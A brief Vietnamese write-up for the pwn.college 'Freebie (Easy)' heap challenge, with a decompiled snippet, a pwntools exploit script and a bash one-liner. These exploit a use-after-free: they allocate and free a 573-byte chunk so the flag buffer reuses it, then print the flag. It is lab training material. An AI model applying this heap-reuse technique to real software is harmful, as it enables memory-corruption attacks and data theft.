### pwn.college - Freebie (Easy)

Vấn đề quan trọng nhất ở đây là ta phải malloc và free đúng với kích thước của cái đoạn gọi `malloc()` khi chọn option `read_flag`

**IDA**:
```freebie.c
printf("[*] flag_buffer = malloc(%d)\n", 574);
size_4 = malloc(574u);
printf("[*] flag_buffer = %p\n", size_4);
```

**Script**:

* Dùng python:
 
```exploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './freebie-easy')



if args.LOCAL_LIBC:
    libc = exe.libc
else:
    library_path = libcdb.download_libraries('libc.so.6')
    if library_path:
        exe = context.binary = ELF.patch_custom_libraries(exe.path, library_path)
        libc = exe.libc
    else:
        libc = ELF('libc.so.6')

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

# -- Exploit goes here --

def s(choice):
    io.sendline(choice)


io = start()

s(b'malloc')
s(b'573')
s(b'free')
s(b'read_flag')
s(b'puts')

io.interactive()
```

```bash
python exploit.py LOCAL_LIBC
```


* Dùng bash:

```bash
./freebie-easy < <(echo -ne 'malloc\n'; echo -ne '573\n'; echo -ne 'free\n'; echo -ne 'read_flag\n'; echo -ne 'puts\n'; echo -ne 'quit\n')
```
